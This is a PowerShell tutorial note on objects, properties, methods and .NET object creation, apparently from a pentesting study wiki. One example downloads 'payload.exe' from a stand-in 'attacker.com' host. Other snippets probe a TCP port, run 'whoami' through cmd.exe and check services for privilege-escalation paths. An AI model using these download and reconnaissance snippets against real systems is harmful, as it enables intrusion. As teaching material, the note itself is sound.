# PowerShell Objects

> **Understanding Object-Oriented Data in PowerShell**

## 🎯 Overview

PowerShell is fundamentally different from traditional shells because it works with **objects** rather than plain text. Everything in PowerShell is an object derived from .NET Framework classes, providing rich properties and methods for data manipulation.

## 🏗️ Object Fundamentals

### What are Objects?
- **Definition**: Representations of data with properties and methods
- **Origin**: Derived from **.NET Framework classes**
- **Structure**: Combination of data (properties) and actions (methods)
- **Advantage**: Rich manipulation capabilities beyond simple text processing

### Object Components
1. **Properties**: Data attributes (Name, Id, Path, etc.)
2. **Methods**: Actions that can be performed (Kill, Start, etc.)
3. **Events**: Notifications when something changes
4. **Types**: Object class and inheritance hierarchy

## 🔍 Object Exploration

### [[Get-Member]] - Object Analysis
```powershell
# Explore all properties and methods
Get-Process | Get-Member

# Show only properties
Get-Process | Get-Member -MemberType Property

# Show only methods
Get-Process | Get-Member -MemberType Method

# Explore specific object
Get-Process chrome | Get-Member
```

### Object Type Information
```powershell
# Get object type
(Get-Process)[0].GetType().FullName
# Result: System.Diagnostics.Process

# Get all unique types in collection
Get-Service | ForEach-Object {$_.GetType().FullName} | Select-Object -Unique
```

## 📊 Working with Properties

### Accessing Properties
```powershell
# Direct property access
$process = Get-Process notepad
$process.Name
$process.Id
$process.Path

# Pipeline property selection
Get-Process | Select-Object Name, Id, CPU

# Specific properties with Format-List
Get-Process chrome, firefox | Format-List Name, Id, Path
```

### Property Examples
```powershell
# Process properties
Get-Process | Select-Object Name, Id, WorkingSet, Path

# Service properties
Get-Service | Select-Object Name, Status, ServiceType

# File properties
Get-ChildItem | Select-Object Name, Length, LastWriteTime
```

## ⚡ Using Object Methods

### Method Invocation
```powershell
# Kill a process using Kill() method
Get-Process -Name "notepad" | ForEach-Object {$_.Kill()}

# Alternative syntax
(Get-Process -Name "notepad").Kill()

# Start a service
(Get-Service -Name "Spooler").Start()

# Stop a service
(Get-Service -Name "Spooler").Stop()
```

### Common Object Methods
```powershell
# Process methods
Get-Process | Get-Member -MemberType Method
# Methods: Kill(), Start(), WaitForExit(), etc.

# Service methods  
Get-Service | Get-Member -MemberType Method
# Methods: Start(), Stop(), Pause(), Continue(), etc.

# String methods
"Hello World".ToUpper()
"Hello World".Split(" ")
"Hello World".Replace("World", "PowerShell")
```

## 🔮 Creating .NET Objects

### [[New-Object]] Cmdlet
```powershell
# Create WebClient object for downloads
$webclient = New-Object System.Net.WebClient

# Download file
$url = "https://attacker.com/payload.exe"
$file = "C:\temp\payload.exe"
$webclient.DownloadFile($url, $file)
```

### Common .NET Objects for Pentesting
```powershell
# TCP Client for port scanning
$socket = New-Object System.Net.Sockets.TcpClient
$socket.Connect("192.168.1.1", 80)

# HTTP Web Request
$request = New-Object System.Net.WebRequest
$response = $request.Create("http://target.com").GetResponse()

# Process object
$process = New-Object System.Diagnostics.Process
$process.StartInfo.FileName = "cmd.exe"
$process.StartInfo.Arguments = "/c whoami"
$process.Start()
```

## 🔄 Object Collections

### Working with Arrays
```powershell
# Get collection of objects
$processes = Get-Process

# Access individual objects
$processes[0]  # First process
$processes[-1] # Last process

# Count objects
$processes.Count

# Filter collections
$runningServices = Get-Service | Where-Object {$_.Status -eq "Running"}
```

### Object Enumeration
```powershell
# Process each object in collection
Get-Process | ForEach-Object {
    Write-Host "Process: $($_.Name) - PID: $($_.Id)"
}

# Service enumeration
Get-Service | ForEach-Object {
    if ($_.Status -eq "Running") {
        Write-Host "$($_.Name) is running"
    }
}
```

## 🛠️ Practical Object Manipulation

### System Information Objects
```powershell
# Operating System object
$os = Get-WmiObject -Class Win32_OperatingSystem
$os | Select-Object Caption, Version, TotalVisibleMemorySize

# Computer System object
$computer = Get-WmiObject -Class Win32_ComputerSystem
$computer | Select-Object Name, Manufacturer, Model, TotalPhysicalMemory
```

### Network Objects
```powershell
# Network adapter objects
$adapters = Get-WmiObject -Class Win32_NetworkAdapter
$adapters | Where-Object {$_.NetEnabled -eq $true} | Select-Object Name, MACAddress

# TCP connection objects
$connections = Get-NetTCPConnection
$connections | Where-Object {$_.State -eq "Established"} | Select-Object LocalPort, RemoteAddress
```

### File System Objects
```powershell
# File objects with properties
Get-ChildItem C:\Users | ForEach-Object {
    if ($_.PSIsContainer) {
        Write-Host "Directory: $($_.Name)"
    } else {
        Write-Host "File: $($_.Name) - Size: $($_.Length)"
    }
}
```

## 🎯 Advanced Object Techniques

### Custom Object Creation
```powershell
# Create custom object with properties
$customObject = New-Object PSObject -Property @{
    Name = "Target System"
    IP = "192.168.1.100"
    OS = "Windows 10"
    Ports = @(80, 443, 445)
}

$customObject | Format-List
```

### Object Comparison
```powershell
# Compare objects
$before = Get-Process
Start-Sleep 5
$after = Get-Process

# Find new processes
Compare-Object $before $after -Property Name
```

### Object Serialization
```powershell
# Export objects to XML
Get-Process | Export-Clixml processes.xml

# Import objects from XML
$importedProcesses = Import-Clixml processes.xml
```

## 💡 Practical Examples

### Process Analysis
```powershell
# Analyze process objects for security assessment
Get-Process | ForEach-Object {
    $proc = $_
    if ($proc.Path -and (Test-Path $proc.Path)) {
        $file = Get-Item $proc.Path
        [PSCustomObject]@{
            Name = $proc.Name
            PID = $proc.Id
            Path = $proc.Path
            Company = $file.VersionInfo.CompanyName
            Signed = (Get-AuthenticodeSignature $proc.Path).Status
        }
    }
} | Format-Table -AutoSize
```

### Service Vulnerability Assessment
```powershell
# Check service objects for privilege escalation opportunities
Get-WmiObject -Class Win32_Service | ForEach-Object {
    if ($_.PathName -match '^"?([^"]*)"?') {
        $exePath = $matches[1]
        if (Test-Path $exePath) {
            $acl = Get-Acl $exePath
            [PSCustomObject]@{
                ServiceName = $_.Name
                Path = $exePath
                StartMode = $_.StartMode
                State = $_.State
                Owner = $acl.Owner
            }
        }
    }
} | Where-Object {$_.Owner -notlike "*SYSTEM*"} | Format-Table -AutoSize
```

## 🔗 Related Topics

- **[[.NET Objects in PowerShell]]** - Creating and using .NET objects
- **[[PowerShell Pipelining]]** - Passing objects between cmdlets
- **[[Get-Member]]** - Object exploration techniques
- **[[New-Object]]** - Creating custom objects
- **[[PowerShell Cmdlets]]** - Commands that work with objects

## 🏷️ Tags

#powershell #objects #dotnet #properties #methods #object-oriented

---

**Previous**: [[PowerShell Pipelining]]  
**Next**: [[PowerShell Modules]]
